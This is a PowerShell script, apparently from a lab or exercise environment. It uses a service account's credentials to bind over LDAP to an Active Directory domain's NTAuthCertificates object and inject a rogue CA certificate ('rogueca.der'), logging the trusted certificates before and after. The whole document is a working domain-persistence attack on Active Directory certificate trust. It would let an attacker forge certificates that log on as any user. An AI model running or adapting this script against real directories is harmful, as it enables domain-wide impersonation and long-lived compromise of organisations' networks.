$out = 'C:\Windows\Temp\ntauth_add.txt'
$L = New-Object System.Collections.Generic.List[string]
$pw = '[redacted]'
$L.Add("TIME " + (Get-Date).ToString('s'))
try {
  $newBytes = [System.IO.File]::ReadAllBytes('C:\Windows\Temp\rogueca.der')
  $L.Add("NEW_LEN=" + $newBytes.Length)
  $p1 = 'LDAP://192.168.140.40:389/CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransommit,DC=summit'
  $de = New-Object System.DirectoryServices.DirectoryEntry($p1, 'CYPHER.LOCAL\svc-pkibridge', $pw)
  $de.RefreshCache()
  $vals = $de.Properties['cACertificate']
  $L.Add("BEFORE_COUNT=" + $vals.Count)
  foreach ($v in $vals) { $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2(,[byte[]]$v); $L.Add("BEFORE " + $c.Thumbprint + " " + $c.Subject) }
  $de.Properties['cACertificate'].Add($newBytes)
  $de.CommitChanges()
  $L.Add("COMMIT_OK")
  $de2 = New-Object System.DirectoryServices.DirectoryEntry($p1, 'CYPHER.LOCAL\svc-pkibridge', $pw)
  $de2.RefreshCache()
  $vals2 = $de2.Properties['cACertificate']
  $L.Add("AFTER_COUNT=" + $vals2.Count)
  foreach ($v in $vals2) { $c = New-Object System.Security.Cryptography.X509Certificates.X509Certificate2(,[byte[]]$v); $L.Add("AFTER " + $c.Thumbprint + " " + $c.Subject) }
} catch { $L.Add("ERR " + $_.Exception.ToString()) }
[System.IO.File]::WriteAllLines($out, $L)
